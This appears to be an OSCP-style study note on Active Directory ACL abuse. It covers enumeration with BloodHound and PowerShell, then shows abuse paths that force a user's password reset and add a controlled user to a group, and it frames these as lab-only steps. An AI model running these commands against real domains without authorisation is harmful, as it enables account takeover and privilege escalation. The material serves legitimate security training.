# Active Directory ACL Abuse

## Objective
Identify and validate an effective discretionary ACL that allows the current principal to modify a user, group or other AD object in a way that changes access.

## Minimal theory
An ACE grants a principal specific rights over an object. Common dangerous rights include GenericAll, GenericWrite, WriteDACL, WriteOwner, ForceChangePassword and AddMember. The right must apply to the correct object and be effective after inheritance and deny rules.

## Enumeration

**Kali / Linux**
```bash
# Collect AD object and ACL relationship data for BloodHound analysis.
bloodhound-python -d __DOMAIN_FQDN__ -u __USERNAME__ -p '__PASSWORD__' -dc __DC_HOST__ -c All
```

**PowerShell, ActiveDirectory module**
```powershell
# Read the target object's distinguished name.
Get-ADUser -Identity __TARGET_USER__ -Properties DistinguishedName
# Read the object's security descriptor.
(Get-Acl "AD:\__OBJECT_DN__").Access | Format-Table IdentityReference,ActiveDirectoryRights,AccessControlType,ObjectType,IsInherited
```

**CMD.exe**
```cmd
REM Display the current identity and group memberships before assessing an ACL path.
whoami /all
REM Query a domain user's basic directory information.
net user __TARGET_USER__ /domain
```
CMD has no built-in equivalent for reading and interpreting an AD object's full security descriptor. Use PowerShell or an AD-aware tool for that operation.

## Common abuse paths

### ForceChangePassword
```powershell
# Reset the target user's password when the current principal has the required extended right.
Set-ADAccountPassword -Identity __TARGET_USER__ -Reset -NewPassword (Read-Host -AsSecureString)
```
This changes the account password. Use only in a lab and record the impact.

### AddMember
```powershell
# Add a controlled user to a group when the current principal has effective membership-write rights.
Add-ADGroupMember -Identity '__TARGET_GROUP__' -Members '__USERNAME__'
# Verify membership.
Get-ADGroupMember -Identity '__TARGET_GROUP__'
```

### GenericAll / WriteDACL / WriteOwner
These rights are not a single universal exploit. Determine the exact object and permitted modification first. Use BloodHound to identify a candidate path, then inspect the object's ACL and verify the right before making a lab change.

## Command breakdown
- `bloodhound-python -c All`: collects supported AD data for graph analysis.
- `Get-Acl AD:\...`: reads the AD provider security descriptor.
- `ActiveDirectoryRights`: rights represented by each ACE.
- `Set-ADAccountPassword -Reset`: resets a user's password, requiring appropriate rights.
- `Add-ADGroupMember`: changes group membership, requiring appropriate rights.
- `Get-ADGroupMember`: verifies current group membership.

## Verification
Re-query the changed object and test the new access only against the in-scope service. Record the starting principal, target object, exact ACE, resulting change and rollback plan.

## Troubleshooting
- **Insufficient access rights**: wrong object, ineffective/inherited ACE, deny ACE or missing extended right.
- **AD: drive missing**: ActiveDirectory PowerShell module/RSAT is not loaded.
- **Identity not found**: use the correct sAMAccountName or distinguished name.
- **BloodHound path not exploitable**: collection may be incomplete or the edge may require additional conditions.

## OSCP notes
ACL abuse is about matching the right to the correct object. Do not memorise a single command without understanding which permission makes it possible.

## References
- https://learn.microsoft.com/en-us/powershell/module/activedirectory/
- https://github.com/SpecterOps/BloodHound
